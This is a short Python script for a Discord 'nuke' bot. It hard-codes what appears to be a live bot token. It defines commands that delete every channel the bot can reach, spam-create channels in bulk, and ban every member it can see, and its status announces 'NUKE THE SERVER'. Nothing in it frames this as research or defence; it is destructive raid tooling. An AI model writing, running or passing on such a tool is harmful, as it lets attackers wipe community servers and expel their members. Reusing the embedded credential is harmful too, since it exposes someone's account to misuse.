import discord
from discord.ext import commands
from discord.ext.commands import bot

TOKEN = 'ODY2OTczMDc4MDcxMDE3NDky.YPaVmQ.mHM2IMcu49psmz0GhZQZ6zYuaIM'
client = commands.Bot(command_prefix='.')


@client.event
async def on_ready():
    game = discord.Game('NUKE THE SERVER')
    print('Ready to nuke')
    await client.change_presence(status=discord.Status.dnd, activity=game)


def delete_all_channels():
    @client.command()
    async def nuke(ctx):
        for channel in list(client.get_all_channels()):
            await channel.delete()
        new_channel = 'server nuked'
        await ctx.guild.create_text_channel(name=new_channel)
        print('Server nuked')


def spam_new_channels():
    @client.command()
    async def create(ctx, channelName, amount=1):
        for new_channel in range(0, int(amount)):
            await ctx.guild.create_text_channel(name=channelName)
            print(f'{channelName} was created')

    @create.error
    async def create_error(ctx, error):
        if isinstance(error, discord.ext.commands.MissingRequiredArgument):
            await ctx.send('Pls mention all of the required arguments')


def ban_all():
    @client.command()
    async def ban(ctx):
        for member in list(client.get_all_members()):
            print(member)
            await ctx.ban(member)


spam_new_channels()
delete_all_channels()
ban_all()
client.run(TOKEN)
